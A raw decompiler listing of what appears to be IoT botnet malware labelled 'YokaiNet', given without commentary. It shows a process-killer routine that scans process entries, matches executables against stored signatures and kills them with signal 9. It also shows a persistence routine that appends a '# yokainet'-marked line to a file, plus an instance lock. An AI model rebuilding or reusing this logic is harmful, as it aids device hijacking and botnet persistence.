  thunk_FUN_0001d850(6);
  uVar3 = FUN_0001e5b0(6,0);
  iVar2 = FUN_00035cac(uVar3,0);
  if (iVar2 != -1) {
LAB_0001a348:
    do {
      do {
        do {
          iVar4 = FUN_00020054(local_2230,0x200,iVar2);
          if (iVar4 == 0) goto LAB_0001a4c4;
          if (local_2230[0] == 0x3a || local_2230[0] == 0) {
            iVar4 = 0;
            bVar10 = local_2230[0];
          }
          else {
            pbVar11 = local_2230;
            iVar4 = 0;
            do {
              pbVar11 = pbVar11 + 1;
              bVar10 = *pbVar11;
              iVar4 = iVar4 + 1;
            } while (bVar10 != 0 && bVar10 != 0x3a);
          }
        } while (bVar10 == 0);
        iVar9 = iVar4 + 2;
        if ((local_2230[iVar4 + 2] & 0xdf) != 0) {
          pbVar11 = local_2230 + iVar4 + 2;
          do {
            pbVar11 = pbVar11 + 1;
            iVar9 = iVar9 + 1;
          } while ((*pbVar11 & 0xdf) != 0);
        }
        local_2230[iVar9] = 0;
        uVar3 = FUN_0001fbbc(local_2230 + iVar4 + 2);
        iVar4 = FUN_0001ff04(local_2230 + iVar4 + 2,uVar3,&local_2240);
      } while (iVar4 == -1);
      bVar8 = false;
      iVar4 = iVar9 + 1;
      pbVar11 = local_2230 + iVar9 + 2;
      iVar9 = 0;
      bVar1 = false;
LAB_0001a424:
      bVar10 = *pbVar11;
      iVar4 = iVar4 + 1;
      if (bVar10 != 0) {
        while (pbVar11 = pbVar11 + 1, bVar10 != 9 && bVar10 != 0x20) {
          if (!bVar1) goto LAB_0001a424;
          iVar9 = iVar9 + 1;
          bVar1 = false;
          if (iVar9 != 1) {
            if (iVar9 != 7) goto LAB_0001a424;
            if (!bVar8) goto LAB_0001a348;
            iVar9 = iVar4;
            if ((bVar10 & 0xdf) != 0) {
              pbVar11 = local_2230 + iVar4;
              do {
                pbVar11 = pbVar11 + 1;
                iVar9 = iVar9 + 1;
              } while ((*pbVar11 & 0xdf) != 0);
            }
            goto LAB_0001a488;
          }
          iVar4 = iVar4 + 1;
          bVar10 = *pbVar11;
          if (*pbVar11 == 0x41) {
            bVar8 = true;
          }
          if (bVar10 == 0) goto LAB_0001a47c;
        }
        bVar1 = true;
        goto LAB_0001a424;
      }
LAB_0001a47c:
      iVar9 = iVar4;
      if (!bVar8) goto LAB_0001a348;
LAB_0001a488:
      local_2230[iVar9] = 0;
      iVar9 = FUN_0001fbbc(local_2230 + iVar4);
    } while (0xf < iVar9);
    FUN_0001fc40(&local_2250,local_2230 + iVar4);
LAB_0001a4c4:
    local_2258 = &local_2250;
    FUN_00035324(iVar2);
    iVar2 = FUN_0001fbbc(local_2258);
    if (iVar2 != 0) {
      FUN_0001e5b0(3,0);
      iVar2 = FUN_000335b8();
      if (iVar2 != 0) {
        iVar4 = 0;
LAB_0001a508:
LAB_0001a514:
        iVar9 = FUN_000336e0(iVar2);
        if (iVar9 != 0) {
          if (iVar4 == 0) {
            do {
              if (*(byte *)(iVar9 + 0x13) - 0x30 < 10) {
                uVar3 = FUN_0001e5b0(3,0);
                iVar9 = iVar9 + 0x13;
                FUN_0001fc40(auStack_202c,uVar3);
                iVar5 = FUN_0001fbbc(auStack_202c);
                FUN_0001fc40(auStack_202c + iVar5,iVar9);
                iVar5 = FUN_0001fbbc(auStack_202c);
                uVar3 = FUN_0001e5b0(4,0);
                FUN_0001fc40(auStack_202c + iVar5,uVar3);
                iVar5 = FUN_00035ff4(auStack_202c,auStack_102c,0x1000);
                if (iVar5 != -1) goto code_r0x0001a5ac;
              }
              iVar9 = FUN_000336e0(iVar2);
              if (iVar9 == 0) goto LAB_0001a784;
            } while( true );
          }
          iVar4 = 1;
        }
LAB_0001a784:
        FUN_000336a0(iVar2);
        goto LAB_0001a78c;
      }
      iVar4 = 0;
LAB_0001a78c:
      FUN_0003482c(1);
      thunk_FUN_0001d850(3);
      thunk_FUN_0001d850(4);
      thunk_FUN_0001d850(5);
      thunk_FUN_0001d850(6);
      goto LAB_0001a7b4;
    }
    thunk_FUN_0001d850(3);
    thunk_FUN_0001d850(4);
    thunk_FUN_0001d850(5);
    thunk_FUN_0001d850(6);
  }
  iVar4 = 0;
LAB_0001a7b4:
  if (local_2c == *DAT_0001a834) {
    return iVar4;
  }
  FUN_00038940();
code_r0x0001a5ac:
  uVar3 = FUN_0001e5b0(3,0);
  FUN_0001fc40(auStack_202c,uVar3);
  iVar5 = FUN_0001fbbc(auStack_202c);
  FUN_0001fc40(auStack_202c + iVar5,iVar9);
  iVar5 = FUN_0001fbbc(auStack_202c);
  uVar3 = FUN_0001e5b0(5,0);
  FUN_0001fc40(auStack_202c + iVar5,uVar3);
  iVar5 = FUN_000335b8(auStack_202c);
  if (iVar5 != 0) goto code_r0x0001a60c;
  goto LAB_0001a514;
code_r0x0001a60c:
  iVar6 = FUN_000336e0(iVar5);
  if (iVar6 != 0) {
LAB_0001a61c:
    if (iVar4 == 0) {
      do {
        FUN_0001fcb0(auStack_102c,0x1000);
        uVar3 = FUN_0001e5b0(3,0);
        FUN_0001fc40(auStack_202c,uVar3);
        iVar7 = FUN_0001fbbc(auStack_202c);
        FUN_0001fc40(auStack_202c + iVar7,iVar9);
        iVar7 = FUN_0001fbbc(auStack_202c);
        uVar3 = FUN_0001e5b0(5,0);
        FUN_0001fc40(auStack_202c + iVar7,uVar3);
        iVar7 = FUN_0001fbbc(auStack_202c);
        FUN_0001fc40(auStack_202c + iVar7,&DAT_0007d944);
        iVar7 = FUN_0001fbbc(auStack_202c);
        FUN_0001fc40(auStack_202c + iVar7,iVar6 + 0x13);
        iVar6 = FUN_00035ff4(auStack_202c,auStack_102c,0x1000);
        if (iVar6 != -1) {
          uVar3 = FUN_0001fbbc(auStack_102c);
          iVar6 = FUN_0001ff04(auStack_102c,uVar3,local_2258);
          if (iVar6 != -1) goto code_r0x0001a6e0;
        }
        iVar6 = FUN_000336e0(iVar5);
        if (iVar6 == 0) {
          FUN_000336a0(iVar5);
          goto LAB_0001a508;
        }
      } while( true );
    }
  }
LAB_0001a708:
  FUN_000336a0(iVar5);
  goto LAB_0001a508;
code_r0x0001a6e0:
  uVar3 = FUN_0001fcc0(iVar9,10);
  FUN_00021a80(uVar3,9);
  iVar6 = FUN_000336e0(iVar5);
  iVar4 = 1;
  if (iVar6 == 0) goto LAB_0001a708;
  goto LAB_0001a61c;
}

// ---- FUN_0001a838 @ 0001a838 ----

void FUN_0001a838(void)

{
  int iVar1;
  
  iVar1 = FUN_00033878();
  if (iVar1 != 0) {
    DAT_0009642c = iVar1;
    return;
  }
  FUN_0001c098();
  FUN_0001fbe0(s_YokaiNet_Key_9F3A2C7D_00096408);
  do {
    FUN_0003482c(2);
    FUN_00019a08();
  } while( true );
}

// ---- FUN_0001a878 @ 0001a878 ----

void FUN_0001a878(void)

{
  if (DAT_0009642c == -1) {
    return;
  }
  FUN_00021a80(DAT_0009642c,9);
  DAT_0009642c = 0xffffffff;
  return;
}

// ---- FUN_0001a8a4 @ 0001a8a4 ----

void FUN_0001a8a4(int param_1)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  undefined4 *puVar8;
  byte *pbVar9;
  byte *pbVar10;
  byte *pbVar11;
  undefined1 *puVar12;
  int *piVar13;
  undefined1 *puVar14;
  byte local_112c [256];
  byte abStack_102c [4096];
  uint local_2c [2];
  
  local_2c[0] = *DAT_0001abcc;
  FUN_00031a70(local_112c,0,0x100,0);
  if (param_1 == 0) {
    uVar3 = 0;
    goto LAB_0001aa4c;
  }
  *(undefined2 *)(param_1 + 0x105) = 0;
  iVar1 = FUN_000300c0(0x100,1);
  FUN_00031a70(local_112c,0,0x100);
  uVar7 = (uint)*(byte *)(param_1 + 4);
  if (uVar7 != 0) {
    iVar2 = FUN_00031e30(param_1 + 5);
    uVar7 = iVar2 + 1;
  }
  FUN_00031520(iVar1,param_1 + 4,(uVar7 & 0xffff) + 1);
  puVar8 = (undefined4 *)(iVar1 + (uVar7 & 0xffff));
  *puVar8 = 0x657865;
  *(undefined1 *)((int)puVar8 + 3) = 0;
  iVar2 = FUN_00035ff4(iVar1,local_112c,0x100);
  pbVar11 = DAT_000976c0;
  if (0 < iVar2) {
    iVar4 = 0;
    local_112c[iVar2] = 0;
    pbVar10 = local_112c;
    do {
      pbVar9 = pbVar10 + 1;
      if (DAT_000976c0[iVar4] == *pbVar10) {
        iVar4 = iVar4 + 1;
        if (iVar4 == 0x100) {
          uVar7 = (uint)local_112c[0];
          if (uVar7 != 0) {
            iVar2 = FUN_00031e30(local_112c + 1);
            uVar7 = iVar2 + 1;
          }
          FUN_00031520(param_1 + 0x106,local_112c,uVar7 + 1);
          *(undefined2 *)(param_1 + 0x106 + uVar7) = 0x3a;
          uVar5 = (uint)*pbVar11;
          if (uVar5 != 0) {
            iVar2 = FUN_00031e30(pbVar11 + 1);
            uVar5 = iVar2 + 1;
          }
          pbVar9 = pbVar11 + -1;
          pbVar10 = (byte *)(param_1 + uVar7 + 0x106);
          do {
            pbVar9 = pbVar9 + 1;
            pbVar10 = pbVar10 + 1;
            *pbVar10 = *pbVar9;
          } while (pbVar9 != pbVar11 + (uVar5 & 0xffff));
          *(undefined1 *)(param_1 + 0x105) = 2;
          FUN_0002f648(iVar1);
          uVar3 = 1;
          goto LAB_0001aa4c;
        }
      }
      else {
        iVar4 = 0;
      }
      pbVar10 = pbVar9;
    } while (abStack_102c != pbVar9);
    iVar2 = FUN_00035cac(local_112c,0);
    if (iVar2 != 0) {
      FUN_00031a70(abStack_102c,0,0x1000);
LAB_0001aae8:
      do {
        uVar7 = FUN_00035f2c(iVar2,abStack_102c,0x1000);
        if ((int)uVar7 < 1) goto LAB_0001abb8;
        if (DAT_000976c6 != 0) {
          piVar13 = (int *)(DAT_000976c8 + -4);
          uVar5 = 0;
          while( true ) {
            piVar13 = piVar13 + 1;
            iVar4 = *piVar13;
            if ((uVar7 & 0xffff) != 0) break;
LAB_0001aba4:
            uVar5 = uVar5 + 1;
            if (uVar5 == DAT_000976c6) goto LAB_0001aae8;
          }
          uVar6 = 0;
          pbVar11 = abStack_102c;
LAB_0001ab54:
          pbVar10 = pbVar11 + 1;
          if (*(byte *)(iVar4 + uVar6) == *pbVar11) {
            uVar6 = uVar6 + 1;
            if (uVar6 == *(ushort *)(iVar4 + 0x200)) {
              puVar14 = (undefined1 *)(iVar4 + -1);
              puVar12 = (undefined1 *)(param_1 + 0x105);
              do {
                puVar14 = puVar14 + 1;
                puVar12 = puVar12 + 1;
                *puVar12 = *puVar14;
              } while (puVar14 != (undefined1 *)(iVar4 + uVar6));
              *(undefined1 *)(param_1 + 0x105) = 1;
              goto LAB_0001aae8;
            }
          }
          else {
            uVar6 = 0;
          }
          pbVar11 = pbVar10;
          if (abStack_102c + (uVar7 & 0xffff) == pbVar10) goto LAB_0001aba4;
          goto LAB_0001ab54;
        }
      } while( true );
    }
  }
  *(undefined1 *)(param_1 + 0x107) = 0x46;
  *(undefined2 *)(param_1 + 0x105) = 0x4e01;
  goto LAB_0001aa8c;
LAB_0001abb8:
  FUN_00035324(iVar2);
LAB_0001aa8c:
  FUN_0002f648(iVar1);
  uVar3 = 1;
LAB_0001aa4c:
  if ((local_2c[0] ^ *DAT_0001abcc) == 0) {
    return;
  }
  FUN_00038940(uVar3,local_2c,local_2c[0] ^ *DAT_0001abcc,0);
}

// ---- FUN_0001abd0 @ 0001abd0 ----

void FUN_0001abd0(undefined4 *param_1)

{
  byte bVar1;
  ushort uVar2;
  int iVar3;
  int iVar4;
  byte *pbVar5;
  byte *pbVar6;
  undefined1 *puVar7;
  char cVar8;
  uint uVar9;
  undefined4 *puVar10;
  int iVar11;
  uint uVar12;
  byte *pbVar13;
  undefined1 *puVar14;
  int *piVar15;
  byte local_12c [256];
  int local_2c [2];
  
  local_2c[0] = *DAT_0001b1d8;
  if (param_1 == (undefined4 *)0x0) goto switchD_0001abfc_default;
  switch(*(undefined1 *)(param_1 + 0x41)) {
  case 1:
    *(undefined2 *)((int)param_1 + 0x105) = 0;
    iVar3 = FUN_000300c0(0x100,1);
    FUN_00031a70(local_12c,0,0x100);
    uVar9 = (uint)*(byte *)(param_1 + 1);
    if (uVar9 != 0) {
      iVar4 = FUN_00031e30((int)param_1 + 5);
      uVar9 = iVar4 + 1;
    }
    FUN_00031520(iVar3,param_1 + 1,(uVar9 & 0xffff) + 1);
    iVar4 = iVar3 + (uVar9 & 0xffff);
    puVar14 = (undefined1 *)(iVar4 + -1);
    puVar7 = &DAT_00079b70;
    do {
      puVar14 = puVar14 + 1;
      *puVar14 = *puVar7;
      puVar7 = puVar7 + 1;
    } while (puVar14 != (undefined1 *)(iVar4 + 4));
    *(undefined1 *)(iVar4 + 4) = 0;
    iVar3 = FUN_00035cac(iVar3,0);
    if (iVar3 != 0) {
      FUN_00035f2c(iVar3,local_12c,0xff);
      FUN_00035324(iVar3);
      pbVar13 = DAT_000976bc;
      if (DAT_000976bc != (byte *)0x0) {
        uVar9 = 0;
        pbVar6 = local_12c;
        do {
          pbVar5 = pbVar6 + 1;
          if (DAT_000976bc[uVar9] == *pbVar6) {
            uVar9 = uVar9 + 1;
            if (uVar9 != DAT_000976b8) goto LAB_0001ad68;
            uVar9 = (uint)local_12c[0];
            if (uVar9 != 0) {
              iVar3 = FUN_00031e30(local_12c + 1);
              uVar9 = iVar3 + 1;
            }
            FUN_00031520((int)param_1 + 0x106,local_12c,uVar9 + 1);
            *(undefined2 *)((int)param_1 + 0x106 + uVar9) = 0x3a;
            uVar12 = (uint)*pbVar13;
            if (uVar12 != 0) {
              iVar3 = FUN_00031e30(pbVar13 + 1);
              uVar12 = iVar3 + 1U & 0xffff;
            }
            pbVar6 = pbVar13 + -1;
            pbVar5 = (byte *)((int)param_1 + uVar9 + 0x106);
            do {
              pbVar6 = pbVar6 + 1;
              pbVar5 = pbVar5 + 1;
              *pbVar5 = *pbVar6;
            } while (pbVar6 != pbVar13 + uVar12);
            *(undefined1 *)((int)param_1 + 0x105) = 2;
            goto LAB_0001ac28;
          }
          uVar9 = 0;
LAB_0001ad68:
          pbVar6 = pbVar5;
        } while (pbVar5 != (byte *)local_2c);
      }
      if (DAT_000976cc != 0) {
        uVar9 = 0;
        piVar15 = DAT_000976d0;
        do {
          uVar12 = 0;
          pbVar13 = local_12c;
          do {
            pbVar6 = pbVar13 + 1;
            if (*(byte *)(*piVar15 + uVar12) == *pbVar13) {
              uVar12 = uVar12 + 1;
              if (uVar12 != *(ushort *)(*piVar15 + 0x200)) goto LAB_0001b02c;
              uVar9 = (uint)local_12c[0];
              if (uVar9 != 0) {
                iVar3 = FUN_00031e30(local_12c + 1);
                uVar9 = iVar3 + 1;
              }
              FUN_00031520((int)param_1 + 0x106,local_12c,uVar9 + 1);
              *(undefined2 *)((int)param_1 + 0x106 + uVar9) = 0x3a;
              iVar3 = *piVar15;
              puVar14 = (undefined1 *)((int)param_1 + uVar9 + 0x106);
              puVar7 = (undefined1 *)(iVar3 + -1);
              uVar2 = *(ushort *)(iVar3 + 0x200);
              do {
                puVar7 = puVar7 + 1;
                puVar14 = puVar14 + 1;
                *puVar14 = *puVar7;
              } while ((undefined1 *)(iVar3 + (uint)uVar2) != puVar7);
              *(undefined1 *)((int)param_1 + 0x105) = 1;
              goto LAB_0001b0c4;
            }
            uVar12 = 0;
LAB_0001b02c:
            pbVar13 = pbVar6;
          } while (pbVar6 != (byte *)local_2c);
          uVar9 = uVar9 + 1;
          piVar15 = piVar15 + 1;
        } while (uVar9 != DAT_000976cc);
      }
LAB_0001afb0:
      cVar8 = *(char *)((int)param_1 + 0x105);
      if (cVar8 != '\0') goto LAB_0001af80;
LAB_0001afbc:
      bVar1 = *(byte *)(param_1 + 0x41);
      if (bVar1 != 3 && bVar1 < 5) {
        *(byte *)(param_1 + 0x41) = bVar1 + 1;
        goto switchD_0001abfc_default;
      }
    }
    break;
  case 2:
    *(undefined2 *)((int)param_1 + 0x105) = 0;
    iVar3 = FUN_000300c0(0x100,1);
    FUN_00031a70(local_12c,0,0x100);
    uVar9 = (uint)*(byte *)(param_1 + 1);
    if (uVar9 != 0) {
      iVar4 = FUN_00031e30((int)param_1 + 5);
      uVar9 = iVar4 + 1;
    }
    FUN_00031520(iVar3,param_1 + 1,(uVar9 & 0xffff) + 1);
    puVar10 = (undefined4 *)(iVar3 + (uVar9 & 0xffff));
    *puVar10 = 0x657865;
    *(undefined1 *)((int)puVar10 + 3) = 0;
    iVar4 = FUN_00035ff4(iVar3,local_12c,0x100);
    pbVar13 = DAT_000976c0;
    if (iVar4 < 1) {
      *(undefined1 *)((int)param_1 + 0x107) = 0x46;
      *(undefined2 *)((int)param_1 + 0x105) = 0x4e01;
    }
    else {
      iVar11 = 0;
      local_12c[iVar4] = 0;
      pbVar6 = local_12c;
      do {
        pbVar5 = pbVar6 + 1;
        if (DAT_000976c0[iVar11] == *pbVar6) {
          iVar11 = iVar11 + 1;
          if (iVar11 != 0x100) goto LAB_0001aec8;
          uVar9 = (uint)local_12c[0];
          if (uVar9 != 0) {
            iVar4 = FUN_00031e30(local_12c + 1);
            uVar9 = iVar4 + 1;
          }
          FUN_00031520((int)param_1 + 0x106,local_12c,uVar9 + 1);
          *(undefined2 *)((int)param_1 + 0x106 + uVar9) = 0x3a;
          uVar12 = (uint)*pbVar13;
          if (uVar12 != 0) {
            iVar4 = FUN_00031e30(pbVar13 + 1);
            uVar12 = iVar4 + 1;
          }
          pbVar5 = pbVar13 + -1;
          pbVar6 = (byte *)((int)param_1 + uVar9 + 0x106);
          do {
            pbVar5 = pbVar5 + 1;
            pbVar6 = pbVar6 + 1;
            *pbVar6 = *pbVar5;
          } while (pbVar13 + (uVar12 & 0xffff) != pbVar5);
          *(undefined1 *)((int)param_1 + 0x105) = 2;
          goto LAB_0001af6c;
        }
        iVar11 = 0;
LAB_0001aec8:
        pbVar6 = pbVar5;
      } while (pbVar5 != (byte *)local_2c);
      if (DAT_000976cc != 0) {
        uVar9 = 0;
        piVar15 = DAT_000976d0;
        do {
          uVar12 = 0;
          pbVar13 = local_12c;
          do {
            pbVar6 = pbVar13 + 1;
            if (*(byte *)(*piVar15 + uVar12) == *pbVar13) {
              uVar12 = uVar12 + 1;
              if (uVar12 != *(ushort *)(*piVar15 + 0x200)) goto LAB_0001b128;
              uVar9 = (uint)local_12c[0];
              if (uVar9 != 0) {
                iVar4 = FUN_00031e30(local_12c + 1);
                uVar9 = iVar4 + 1;
              }
              FUN_00031520((int)param_1 + 0x106,local_12c,uVar9 + 1);
              *(undefined2 *)((int)param_1 + 0x106 + uVar9) = 0x3a;
              iVar4 = *piVar15;
              puVar14 = (undefined1 *)((int)param_1 + uVar9 + 0x106);
              puVar7 = (undefined1 *)(iVar4 + -1);
              uVar2 = *(ushort *)(iVar4 + 0x200);
              do {
                puVar7 = puVar7 + 1;
                puVar14 = puVar14 + 1;
                *puVar14 = *puVar7;
              } while ((undefined1 *)(iVar4 + (uint)uVar2) != puVar7);
              *(undefined1 *)((int)param_1 + 0x105) = 1;
              goto LAB_0001af6c;
            }
            uVar12 = 0;
LAB_0001b128:
            pbVar13 = pbVar6;
          } while (pbVar6 != (byte *)local_2c);
          uVar9 = uVar9 + 1;
          piVar15 = piVar15 + 1;
        } while (DAT_000976cc != uVar9);
      }
    }
LAB_0001af6c:
    FUN_0002f648(iVar3);
    cVar8 = *(char *)((int)param_1 + 0x105);
    if (cVar8 == '\0') goto LAB_0001afbc;
LAB_0001af80:
    if (cVar8 == '\x01') {
LAB_0001b0c4:
      *(undefined1 *)(param_1 + 0x41) = 4;
      goto switchD_0001abfc_default;
    }
    if (cVar8 != '\x02') goto switchD_0001abfc_default;
    break;
  case 3:
    iVar3 = FUN_0001a8a4(param_1);
    if (iVar3 != 0) goto LAB_0001afb0;
    break;
  case 4:
    FUN_00021a80(*param_1,9);
    break;
  case 5:
    FUN_00031a70(param_1 + 1,0,0x100);
    FUN_00031a70((int)param_1 + 0x106,0,0x40);
    *param_1 = 0xffffffff;
    *(undefined2 *)(param_1 + 0x41) = 0;
  default:
    goto switchD_0001abfc_default;
  }
LAB_0001ac28:
  *(undefined1 *)(param_1 + 0x41) = 5;
switchD_0001abfc_default:
  if (local_2c[0] != *DAT_0001b1d8) {
    FUN_00038940();
  }
  return;
}

// ---- FUN_0001b1dc @ 0001b1dc ----

void FUN_0001b1dc(void)

{
  ushort uVar1;
  int iVar2;
  undefined1 *puVar3;
  int iVar4;
  uint uVar5;
  undefined1 *puVar6;
  undefined1 *puVar7;
  undefined1 *puVar8;
  
  iVar2 = FUN_000300c0(0x100,1);
  if (DAT_000976c0 != 0) {
    FUN_0002f648();
  }
  puVar8 = (undefined1 *)(iVar2 + -1);
  puVar3 = DAT_0001b308 + 0xf;
  puVar6 = puVar8;
  puVar7 = DAT_0001b308;
  do {
    puVar7 = puVar7 + 1;
    puVar6 = puVar6 + 1;
    *puVar6 = *puVar7;
  } while (puVar3 != puVar7);
  iVar4 = FUN_0002ee64(0x100);
  DAT_000976c0 = iVar4;
  uVar5 = FUN_00035ff4(iVar2,iVar4,0x100);
  *(undefined1 *)(iVar4 + (uVar5 & 0xffff)) = 0;
  FUN_00031a70(iVar2,0,0x100);
  DAT_000976bc = FUN_000300c0(0x100,1);
  puVar7 = DAT_0001b30c + 0x10;
  puVar6 = DAT_0001b30c;
  do {
    puVar6 = puVar6 + 1;
    puVar8 = puVar8 + 1;
    *puVar8 = *puVar6;
  } while (puVar7 != puVar6);
  iVar4 = FUN_00035cac(iVar2,0);
  if (iVar4 == 0) {
    FUN_0002f648(DAT_000976bc);
    DAT_000976b8 = 0;
    DAT_000976bc = 0;
  }
  else {
    uVar1 = FUN_00035f2c(iVar4,DAT_000976bc,0xff);
    DAT_000976b8 = uVar1;
    if (uVar1 == 0) {
      FUN_0002f648(DAT_000976bc);
      DAT_000976b8 = uVar1;
      DAT_000976bc = (uint)uVar1;
      FUN_0002f648(iVar2);
      return;
    }
  }
  FUN_0002f648(iVar2);
  return;
}

// ---- FUN_0001b3cc @ 0001b3cc ----

void FUN_0001b3cc(void)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  int iVar3;
  undefined1 *puVar4;
  int iVar5;
  undefined1 *puVar6;
  uint uVar7;
  int iVar8;
  undefined4 *puVar9;
  int iVar10;
  undefined4 *puVar11;
  int *piVar12;
  
  if (DAT_000976c5 == '\0') {
    return;
  }
  switch(DAT_000976c4) {
  case 0:
    DAT_000976b4 = FUN_000335b8(&DAT_00079448);
    if (DAT_000976b4 != 0) {
      DAT_000976c4 = 1;
      return;
    }
    break;
  case 1:
    iVar8 = 0;
    do {
      if (*(char *)(*(int *)(DAT_000976d4 + iVar8) + 0x104) == '\0') {
        iVar5 = FUN_000336e0(DAT_000976b4);
        iVar10 = DAT_000976d4;
        if (iVar5 == 0) {
          DAT_000976c4 = 2;
        }
        else if (*(byte *)(iVar5 + 0x13) - 0x30 < 10) {
          piVar12 = (int *)(DAT_000976d4 + iVar8);
          puVar9 = *(undefined4 **)(DAT_000976d4 + iVar8);
          uVar2 = FUN_00022b54(iVar5 + 0x13,0,10);
          puVar4 = DAT_0001b5d4;
          iVar10 = *(int *)(iVar10 + iVar8);
          *puVar9 = uVar2;
          puVar6 = (undefined1 *)(iVar10 + 3);
          do {
            puVar4 = puVar4 + 1;
            puVar6 = puVar6 + 1;
            *puVar6 = *puVar4;
          } while (puVar6 != (undefined1 *)(iVar10 + 10));
          uVar7 = (uint)*(byte *)(iVar5 + 0x13);
          iVar10 = *piVar12;
          if (uVar7 != 0) {
            iVar3 = FUN_00031e30(iVar5 + 0x14);
            uVar7 = iVar3 + 1U & 0xffff;
          }
          puVar4 = (undefined1 *)(iVar5 + 0x12);
          puVar6 = (undefined1 *)(iVar10 + 9);
          do {
            puVar4 = puVar4 + 1;
            puVar6 = puVar6 + 1;
            *puVar6 = *puVar4;
          } while ((undefined1 *)(iVar5 + 0x13 + uVar7) != puVar4);
          *(undefined2 *)(*piVar12 + uVar7 + 10) = 0x2f;
          iVar10 = *piVar12;
          *(undefined1 *)(iVar10 + uVar7 + 0xb) = 0;
          *(char *)(iVar10 + 0x104) = *(char *)(iVar10 + 0x104) + '\x01';
        }
      }
      else {
        FUN_0001abd0();
      }
      iVar8 = iVar8 + 4;
    } while (iVar8 != 0x40);
    break;
  case 2:
    iVar8 = 0;
    iVar10 = 0;
    do {
      iVar5 = *(int *)(DAT_000976d4 + iVar8);
      if (*(byte *)(iVar5 + 0x104) != 0) {
        iVar10 = iVar10 + 1;
        if (5 < *(byte *)(iVar5 + 0x104)) {
          *(undefined1 *)(iVar5 + 0x104) = 5;
        }
        FUN_0001abd0(iVar5);
      }
      iVar8 = iVar8 + 4;
    } while (iVar8 != 0x40);
    if (iVar10 < 1) {
      DAT_000976c4 = 3;
    }
    break;
  case 3:
    DAT_000976c4 = 0;
    if (DAT_000976c5 == '\0') {
      if (DAT_000976d4 != 0) {
        FUN_0002f648();
      }
      DAT_000976d4 = FUN_0002ee64(0x40);
      puVar9 = (undefined4 *)(DAT_000976d4 + -4);
      puVar11 = (undefined4 *)(DAT_000976d4 + 0x3c);
      do {
        puVar1 = (undefined4 *)FUN_0002ee64(0x148);
        puVar9 = puVar9 + 1;
        *puVar9 = puVar1;
        FUN_00031a70(puVar1 + 1,0,0x100);
        FUN_00031a70((int)puVar1 + 0x106,0,0x40);
        *puVar1 = 0xffffffff;
        *(undefined2 *)(puVar1 + 0x41) = 0;
      } while (puVar11 != puVar9);
      DAT_000976c5 = 1;
      return;
    }
    if (DAT_000976d4 != 0) {
      FUN_0002f648();
      DAT_000976d4 = 0;
    }
    DAT_000976c5 = 0;
    return;
  }
  return;
}

// ---- FUN_0001b604 @ 0001b604 ----

void FUN_0001b604(void)

{
  if (DAT_00096668 != -1) {
    FUN_00035324();
  }
  DAT_00096668 = 0xffffffff;
  FUN_0003482c(1);
  return;
}

// ---- FUN_0001b634 @ 0001b634 ----

void FUN_0001b634(void)

{
  undefined1 local_d;
  int local_c;
  
  local_c = *DAT_0001b698;
  if (-1 < DAT_00096438) {
    local_d = 0x2e;
    FUN_000360c0(DAT_00096438,&local_d,1);
  }
  if (local_c == *DAT_0001b698) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_0001b69c @ 0001b69c ----

undefined4 FUN_0001b69c(undefined4 param_1,int param_2,int param_3)

{
  int iVar1;
  int *piVar2;
  
  if (param_3 != 0) {
    do {
      while (iVar1 = FUN_000360c0(param_1,param_2,param_3), iVar1 < 0) {
        piVar2 = (int *)FUN_0002165c();
        if (*piVar2 != 4) {
          return 0;
        }
      }
      param_2 = param_2 + iVar1;
      param_3 = param_3 - iVar1;
    } while (param_3 != 0);
  }
  return 1;
}

// ---- FUN_0001b6f4 @ 0001b6f4 ----

void FUN_0001b6f4(void)

{
  undefined1 *puVar1;
  undefined4 uVar2;
  int extraout_r1;
  int iVar3;
  
  thunk_FUN_0001d850(0x29);
  FUN_0001e5b0(0x29,0);
  puVar1 = (undefined1 *)FUN_0001d448();
  thunk_FUN_0001d850(0x29);
  if (puVar1 == (undefined1 *)0x0) {
    DAT_0009a760 = 0x103aecd8;
  }
  else {
    iVar3 = *(int *)(puVar1 + 4);
    uVar2 = FUN_0001c3dc();
    FUN_00020ea0(uVar2,*puVar1);
    DAT_0009a760 = *(undefined4 *)(iVar3 + extraout_r1 * 4);
    FUN_0001d828(puVar1);
  }
  DAT_0009a75c._2_2_ = 0xa5ba;
  return;
}

// ---- FUN_0001b774 @ 0001b774 ----

void FUN_0001b774(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  undefined1 auStack_2014 [8192];
  int local_14;
  
  local_14 = *DAT_0001b8c8;
  iVar1 = FUN_00035cac(param_1,0,param_3,0);
  if (-1 < iVar1) {
    iVar2 = FUN_00035f2c(iVar1,auStack_2014,0x1fff);
    FUN_00035324(iVar1);
    if (0 < iVar2) {
      auStack_2014[iVar2] = 0;
      iVar1 = FUN_000326d0(auStack_2014,"# yokainet");
      if (iVar1 != 0) goto LAB_0001b7fc;
    }
  }
  iVar1 = FUN_00035cac(param_1,0x441,0x180);
  if (-1 < iVar1) {
    iVar2 = FUN_0001b69c(iVar1,"# yokainet",10);
    if ((iVar2 != 0) && (iVar2 = FUN_0001b69c(iVar1,"\n",1), iVar2 != 0)) {
      uVar3 = FUN_00031e30(param_2);
      iVar2 = FUN_0001b69c(iVar1,param_2,uVar3);
      if (iVar2 != 0) {
        FUN_0001b69c(iVar1,"\n",1);
      }
    }
    FUN_00035324(iVar1);
    FUN_000352e0(param_1,0x180);
  }
LAB_0001b7fc:
  if (local_14 == *DAT_0001b8c8) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_0001b8cc @ 0001b8cc ----

void FUN_0001b8cc(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  undefined1 auStack_15c [320];
  int local_1c;
  
  local_1c = *DAT_0001b9f8;
  uVar1 = FUN_00031e30(param_2,param_2,param_3,0);
  uVar2 = FUN_00033e10();
  FUN_000388ac(auStack_15c,0x140,2,0x140,"%s.tmp.%d",param_1,uVar2);
  iVar3 = FUN_00035cac(auStack_15c,0x241,param_3);
  if (-1 < iVar3) {
    iVar4 = FUN_0001b69c(iVar3,param_2,uVar1);
    FUN_00035324(iVar3);
    if (iVar4 != 0) {
      FUN_000352e0(auStack_15c,param_3);
      iVar3 = FUN_000233c8(auStack_15c,param_1);
      if (iVar3 == 0) goto LAB_0001b9c4;
    }
    FUN_0003607c(auStack_15c);
  }
